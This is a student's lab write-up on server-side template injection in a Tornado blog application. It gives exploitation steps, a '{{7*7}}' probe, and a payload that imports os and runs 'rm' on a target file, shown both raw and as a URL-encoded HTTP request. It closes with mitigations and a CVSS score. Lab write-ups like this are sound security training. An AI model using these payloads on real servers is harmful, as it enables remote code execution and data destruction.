# Basic Server-Side Template Injection (Code Context - Tornado)

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application is vulnerable to Server-Side Template Injection (SSTI) due to the unsafe use of the Tornado template engine. User-controlled data is incorporated into template expressions without proper validation or escaping.

The vulnerability exists in the `blog-post-author-display` parameter, which controls how usernames are displayed on blog comments. By manipulating this parameter, an attacker can escape the intended template context and inject arbitrary Tornado template syntax.

Successful exploitation allows execution of arbitrary Python code on the server. In this lab, the vulnerability is used to execute an operating system command that deletes the file `morale.txt` from Carlos's home directory.

---

## Steps to Exploit

1. Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

2. Create a comment on any blog post.
3. Navigate to **My Account**.
4. Change the blog post author display setting.
5. Intercept the request:

```http
POST /my-account/change-blog-post-author-display
```

6. Send the request to Burp Repeater.
7. Modify the `blog-post-author-display` parameter with a test payload:

```text
user.name}}{{7*7}}
```

8. Forward the request.
9. Reload the page containing your comment.
10. Observe that the value `49` is rendered, confirming SSTI.
11. Construct a payload that imports the Python `os` module and executes a system command.
12. Submit the malicious payload.
13. Reload the page containing the comment to trigger template execution.
14. The target file is deleted, solving the lab.

---

## Proof of Concept
![alt text](image-1.png)

### Verification Payload

```text
user.name}}{{7*7}}
```

### Result

```text
Peter Wiener49}}
```

The appearance of `49` confirms that the Tornado template engine evaluates attacker-controlled expressions.

---

### Command Execution Payload

```tornado
{% import os %}
{{os.system('rm /home/carlos/morale.txt')
```

### URL Encoded Payload

```text
user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')
```

### Modified Request

```http
POST /my-account/change-blog-post-author-display HTTP/1.1

blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')
```

### Result

The Tornado template engine executes the injected Python code and runs the operating system command, deleting the target file from the server.

---

## Impact

- Remote code execution on the application server.
- Execution of arbitrary Python code.
- Unauthorized access to sensitive files and data.
- File creation, modification, and deletion.
- Potential privilege escalation.
- Complete compromise of the application and underlying server.

---

## Mitigation / Remediation

1. Never embed user-controlled input directly into template code.
2. Use safe template rendering practices.
3. Strictly separate application logic from presentation templates.
4. Apply input validation and output encoding.
5. Use template sandboxing mechanisms where available.
6. Enforce the principle of least privilege for application processes.
7. Perform secure code reviews of all template rendering functionality.
8. Conduct regular penetration testing to identify SSTI vulnerabilities.

---

## CVSS Score

**CVSS v3.1 Score: 9.8 (Critical)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple template injection payload required)

**Privileges Required:** None (No special privileges required)

**User Interaction:** None (No user interaction required after injection)

**Scope:** Unchanged (Impact remains within the compromised server)

**Confidentiality Impact:** High (Sensitive data may be disclosed)

**Integrity Impact:** High (Files and application data may be modified)

**Availability Impact:** High (System commands may disrupt services)

---

## Conclusion

The application is vulnerable to Server-Side Template Injection through unsafe use of Tornado templates. By escaping the intended template context, an attacker can execute arbitrary Python code and operating system commands on the server. Successful exploitation can result in complete system compromise and therefore represents a critical security risk requiring immediate remediation.
